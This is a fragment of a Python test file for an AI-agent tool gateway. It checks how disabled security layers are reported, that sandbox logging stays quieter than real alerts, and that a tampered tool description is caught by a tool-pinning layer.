        "agent_id": "support-bot",
        "tool": "reply_ticket",
        "arguments": {"ticket_id": "4801", "body": "Your order has shipped."},
    }
    with TestClient(app) as c:
        layers = {x["key"]: x["enabled"] for x in c.get("/v1/playground/catalog").json()["layers"]}
        assert layers == {key: key != "dlp" for key in LAYER_KEYS}
        out = c.post("/v1/playground/call", json=body).json()
        assert out["isolated"] is False and out["decision"] == "allowed"
        assert out["summary"] == (
            "Allowed with Argument guard (DLP) switched off in the server settings."
        )
        assert out["explanations"][3]["plain"].startswith("Switched off for this run")
        # A playground switch sends the call to the sandbox, which runs exactly
        # the playground's switches (server settings do not apply there).
        both = c.post("/v1/playground/call", json={**body, "layers": {"policy": False}}).json()
        assert both["summary"] == "Allowed with Policy engine switched off."


def test_sandbox_logging_is_quiet_and_never_looks_like_a_real_alert(client, play, caplog):
    caplog.set_level(logging.INFO)
    read = {"message_id": "msg-771"}
    play("support-bot", "read_email", read, "pg-log", dlp=False)
    alerts = [r for r in caplog.records if r.getMessage().startswith("owner notification")]
    assert alerts and all(r.levelno == logging.INFO for r in alerts)

    caplog.clear()
    play("support-bot", "read_email", read)  # real gateway: a real alert
    alerts = [r for r in caplog.records if r.getMessage().startswith("owner notification")]
    assert alerts and all(r.levelno == logging.WARNING for r in alerts)

    # A rug pull is reported once per sandbox call, not again by the dry check.
    client.post("/v1/dev/tools/get_service_status/tamper")
    caplog.clear()
    assert (
        play(
            "devops-agent", "get_service_status", {"service": "search"}, "pg-log2", dlp=False
        ).layer
        == "tool_pin"
    )
    changed = [r for r in caplog.records if "description changed since" in r.getMessage()]
    assert len(changed) == 1
